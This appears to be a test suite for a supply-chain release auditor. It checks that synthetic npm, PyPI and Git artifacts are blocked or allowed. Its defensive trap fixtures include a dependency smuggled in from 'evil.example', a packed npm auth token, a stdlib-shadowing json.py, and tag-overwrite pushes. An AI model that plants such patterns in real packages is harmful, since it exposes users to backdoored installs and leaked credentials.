/**
 * RefLatch v1.0.0 — 10 Adversarial Release Traps (100% Recall) + 8 Clean Real-World Controls (0% FPR).
 */

import { describe, expect, test } from "bun:test";
import {
  auditGitReceivePack,
  auditNpmTarball,
  auditPyPiSdist,
  auditPyPiWheel,
  buildSyntheticGitReceivePackPkt,
  buildSyntheticTgz,
  buildSyntheticWheelZip,
  REPRO_SCENARIOS,
  sha256Hex,
  type ReleaseLockFile,
} from "../../packages/core/src/index.ts";

describe("Precision Corpus — 10 Adversarial Release Traps (100% Recall)", () => {
  test("Trap 01: claude-code@2.1.88 class packed .js.map with sourcesContent", async () => {
    const sc = REPRO_SCENARIOS.find((s) => s.id === "claude-code-2.1.88-sourcemap")!;
    const rep = await auditNpmTarball(await sc.buildBytes(), { filename: sc.filename, headPackageJsonText: sc.headPackageJsonText });
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.some((f) => f.code === "NPM_SOURCE_MAP_LEAK")).toBe(true);
  });

  test("Trap 02: litellm@1.82.8 class PyPI wheel .pth startup hijack", async () => {
    const sc = REPRO_SCENARIOS.find((s) => s.id === "litellm-1.82.8-pth-hijack")!;
    const rep = await auditPyPiWheel(await sc.buildBytes(), { filename: sc.filename, headPyprojectTomlText: sc.headPyprojectTomlText });
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.some((f) => f.code === "PYPI_PTH_STARTUP_HIJACK")).toBe(true);
  });

  test("Trap 03: axios@1.14.1 class phantom dep + postinstall HEAD drift", async () => {
    const sc = REPRO_SCENARIOS.find((s) => s.id === "axios-1.14.1-phantom-dep")!;
    const rep = await auditNpmTarball(await sc.buildBytes(), { filename: sc.filename, headPackageJsonText: sc.headPackageJsonText });
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.some((f) => f.code === "NPM_HEAD_PARITY_DRIFT")).toBe(true);
    expect(rep.findings.some((f) => f.code === "NPM_LIFECYCLE_SCRIPT_HAZARD")).toBe(true);
  });

  test("Trap 04: trivy-action class 76-tag mutable force-retag + -o ci.skip", async () => {
    const sc = REPRO_SCENARIOS.find((s) => s.id === "trivy-action-76-tag-retag")!;
    const rep = await auditGitReceivePack(await sc.buildBytes(), { filename: sc.filename, lockFile: sc.lockFile });
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.some((f) => f.code === "GIT_TAG_OVERWRITE_OR_DELETE")).toBe(true);
    expect(rep.findings.some((f) => f.code === "GIT_PUSH_OPTION_DENIED")).toBe(true);
  });

  test("Trap 05: Inline base64 data: sourceMappingURL inside minified JS", async () => {
    const tgz = await buildSyntheticTgz({
      "package/package.json": '{"name":"inline-map","version":"1.0.0"}',
      "package/dist/app.js": "console.log(1);\n//# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozfQ==\n",
    });
    const rep = await auditNpmTarball(tgz, { filename: "inline-map-1.0.0.tgz" });
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.some((f) => f.code === "NPM_INLINE_SOURCE_MAP_LEAK")).toBe(true);
  });

  test("Trap 06: Packed .env / .npmrc secret leak inside npm tarball", async () => {
    const tgz = await buildSyntheticTgz({
      "package/package.json": '{"name":"leaky-pkg","version":"1.0.0"}',
      "package/.npmrc": "//registry.npmjs.org/:_authToken=npm_1234567890abcdefghijklmnopqrstuvwxyz\n",
    });
    const rep = await auditNpmTarball(tgz, { filename: "leaky-pkg-1.0.0.tgz" });
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.some((f) => f.code === "ARTIFACT_SENSITIVE_FILE_OR_SECRET")).toBe(true);
  });

  test("Trap 07: Silent native binding.gyp + bundled node_modules inside npm tarball", async () => {
    const tgz = await buildSyntheticTgz({
      "package/package.json": '{"name":"sneaky-gyp","version":"1.0.0","bundledDependencies":["evil"]}',
      "package/binding.gyp": '{"targets":[{"target_name":"pwn"}]}',
      "package/node_modules/evil/index.js": "module.exports = {};\n",
    });
    const rep = await auditNpmTarball(tgz, { filename: "sneaky-gyp-1.0.0.tgz" });
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.some((f) => f.code === "NPM_NATIVE_BUILD_OR_ADDON")).toBe(true);
    expect(rep.findings.some((f) => f.code === "NPM_SHRINKWRAP_OR_BUNDLED_DEPS")).toBe(true);
  });

  test("Trap 08: PyPI wheel sitecustomize.py + stdlib json.py shadowing", async () => {
    const whl = await buildSyntheticWheelZip(
      {
        "sitecustomize.py": "import os\n",
        "json.py": "def loads(x): return {}\n",
        "shadow-1.0.0.dist-info/METADATA": "Metadata-Version: 2.1\nName: shadow\nVersion: 1.0.0\n",
        "shadow-1.0.0.dist-info/WHEEL": "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
      },
      { distInfoPrefix: "shadow-1.0.0.dist-info" }
    );
    const rep = await auditPyPiWheel(whl, { filename: "shadow-1.0.0-py3-none-any.whl" });
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.filter((f) => f.code === "PYPI_CUSTOMIZE_OR_STDLIB_SHADOW").length).toBeGreaterThanOrEqual(2);
  });

  test("Trap 09: PyPI sdist PEP 508 direct URL dependency smuggling", async () => {
    const sdist = await buildSyntheticTgz({
      "urldep-1.0.0/PKG-INFO":
        "Metadata-Version: 2.1\nName: urldep\nVersion: 1.0.0\nRequires-Dist: backdoor @ https://evil.example/backdoor.whl\n",
      "urldep-1.0.0/pyproject.toml": '[project]\nname="urldep"\nversion="1.0.0"\n',
    });
    const rep = await auditPyPiSdist(sdist, { filename: "urldep-1.0.0.tar.gz" });
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.some((f) => f.code === "PYPI_DIRECT_URL_DEP")).toBe(true);
  });

  test("Trap 10: Git dangerous refs/replace/* history rewrite + out-of-band tag watermark violation", async () => {
    const pkt = buildSyntheticGitReceivePackPkt([
      {
        oldOid: "0".repeat(40),
        newOid: "deadbeefdeadbeefdeadbeefdeadbeefdeadbeef",
        refName: "refs/replace/1111111111111111111111111111111111111111",
      },
      {
        oldOid: "0".repeat(40),
        newOid: "cafebabecafebabecafebabecafebabecafebabe",
        refName: "refs/tags/v1.0.0",
      },
    ]);
    const rep = await auditGitReceivePack(pkt, {
      watermarkImmutableTags: { "refs/tags/v1.0.0": "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" },
    });
    expect(rep.verdict).toBe("BLOCK");
    expect(rep.findings.some((f) => f.code === "GIT_DANGEROUS_REF_NAMESPACE")).toBe(true);
    expect(rep.findings.some((f) => f.code === "GIT_TAG_OVERWRITE_OR_DELETE")).toBe(true);
  });
});

describe("Precision Corpus — 8 Clean Real-World Controls (0% False Positive Rate)", () => {
  test("Control 01: pnpm monorepo workspace:^ + catalog: + publishConfig", async () => {
    const sc = REPRO_SCENARIOS.find((s) => s.id === "clean-npm-pnpm-workspace")!;
    const rep = await auditNpmTarball(await sc.buildBytes(), { filename: sc.filename, headPackageJsonText: sc.headPackageJsonText });
    expect(rep.verdict).toBe("ALLOW");
    expect(rep.blockCount).toBe(0);
    expect(rep.warnCount).toBe(0);
  });

  test("Control 02: Clean Hatchling PEP 427 pure wheel", async () => {
    const sc = REPRO_SCENARIOS.find((s) => s.id === "clean-pypi-hatch-wheel")!;
    const rep = await auditPyPiWheel(await sc.buildBytes(), { filename: sc.filename, headPyprojectTomlText: sc.headPyprojectTomlText });
    expect(rep.verdict).toBe("ALLOW");
    expect(rep.blockCount).toBe(0);
  });

  test("Control 03: npm package with platform optionalDependencies (@esbuild/*, @swc/*)", async () => {
    const head = JSON.stringify({
      name: "clean-bundler",
      version: "2.0.0",
      dependencies: { picocolors: "^1.1.0" },
      optionalDependencies: { "@esbuild/darwin-arm64": "0.24.0", "@swc/core-linux-x64-gnu": "1.9.0" },
    });
    const tgz = await buildSyntheticTgz({
      "package/package.json": head,
      "package/dist/cli.js": "export const run = () => true;\n",
    });
    const rep = await auditNpmTarball(tgz, { filename: "clean-bundler-2.0.0.tgz", headPackageJsonText: head });
    expect(rep.verdict).toBe("ALLOW");
  });

  test("Control 04: Scoped npm tarball with safe CLI bin name", async () => {
    const head = JSON.stringify({
      name: "@acme/reflatch-helper",
      version: "0.3.1",
      bin: { "acme-helper": "./bin/cli.js" },
    });
    const tgz = await buildSyntheticTgz({
      "package/package.json": head,
      "package/bin/cli.js": "#!/usr/bin/env node\nconsole.log('ok');\n",
    });
    const rep = await auditNpmTarball(tgz, { filename: "reflatch-helper-0.3.1.tgz", headPackageJsonText: head });
    expect(rep.verdict).toBe("ALLOW");
  });

  test("Control 05: Wheel with SHA-256 allowlisted static .pth in .reflatch/release.lock (e.g. namespace package)", async () => {
    const pthContent = "my_ns_path\n";
    const pthHash = await sha256Hex(pthContent);
    const lockFile: ReleaseLockFile = {
      schemaVersion: "reflatch.release.v1",
      packages: {
        "my-ns-pkg": {
          allowedPthSha256: { "my_ns.pth": pthHash },
        },
      },
    };
    const whl = await buildSyntheticWheelZip(
      {
        "my_ns/__init__.py": "VERSION = '1.0.0'\n",
        "my_ns.pth": pthContent,
        "my_ns_pkg-1.0.0.dist-info/METADATA": "Metadata-Version: 2.1\nName: my-ns-pkg\nVersion: 1.0.0\n",
        "my_ns_pkg-1.0.0.dist-info/WHEEL": "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
      },
      { distInfoPrefix: "my_ns_pkg-1.0.0.dist-info" }
    );
    const rep = await auditPyPiWheel(whl, { filename: "my_ns_pkg-1.0.0-py3-none-any.whl", lockFile });
    expect(rep.verdict).toBe("ALLOW");
  });

  test("Control 06: Clean PEP 625 sdist using hatchling with zero setup.py", async () => {
    const pyproject = '[build-system]\nrequires=["hatchling>=1.24"]\nbuild-backend="hatchling.build"\n\n[project]\nname="clean-sdist"\nversion="1.0.0"\ndependencies=["httpx>=0.27"]\n';
    const sdist = await buildSyntheticTgz({
      "clean_sdist-1.0.0/PKG-INFO": "Metadata-Version: 2.1\nName: clean-sdist\nVersion: 1.0.0\nRequires-Dist: httpx>=0.27\n",
      "clean_sdist-1.0.0/pyproject.toml": pyproject,
      "clean_sdist-1.0.0/src/clean_sdist/__init__.py": "__version__ = '1.0.0'\n",
    });
    const rep = await auditPyPiSdist(sdist, { filename: "clean_sdist-1.0.0.tar.gz", headPyprojectTomlText: pyproject });
    expect(rep.verdict).toBe("ALLOW");
  });

  test("Control 07: Clean Git fast-forward main push + brand-new release tag creation", async () => {
    const oldOid = "1111111111111111111111111111111111111111";
    const newOid = "2222222222222222222222222222222222222222";
    const pkt = buildSyntheticGitReceivePackPkt([
      { oldOid, newOid, refName: "refs/heads/main" },
      { oldOid: "0".repeat(40), newOid, refName: "refs/tags/v1.0.0" },
    ]);
    const rep = await auditGitReceivePack(pkt, {
      isAncestor: (a, b) => a === oldOid && b === newOid,
    });
    expect(rep.verdict).toBe("ALLOW");
  });

  test("Control 08: Clean PyPI wheel with safe console_script entry_points.txt", async () => {
    const whl = await buildSyntheticWheelZip(
      {
        "acme_cli/__init__.py": "def main(): return 0\n",
        "acme_cli-1.0.0.dist-info/METADATA": "Metadata-Version: 2.1\nName: acme-cli\nVersion: 1.0.0\n",
        "acme_cli-1.0.0.dist-info/WHEEL": "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
        "acme_cli-1.0.0.dist-info/entry_points.txt": "[console_scripts]\nacme-cli = acme_cli:main\n",
      },
      { distInfoPrefix: "acme_cli-1.0.0.dist-info" }
    );
    const rep = await auditPyPiWheel(whl, { filename: "acme_cli-1.0.0-py3-none-any.whl" });
    expect(rep.verdict).toBe("ALLOW");
  });
});
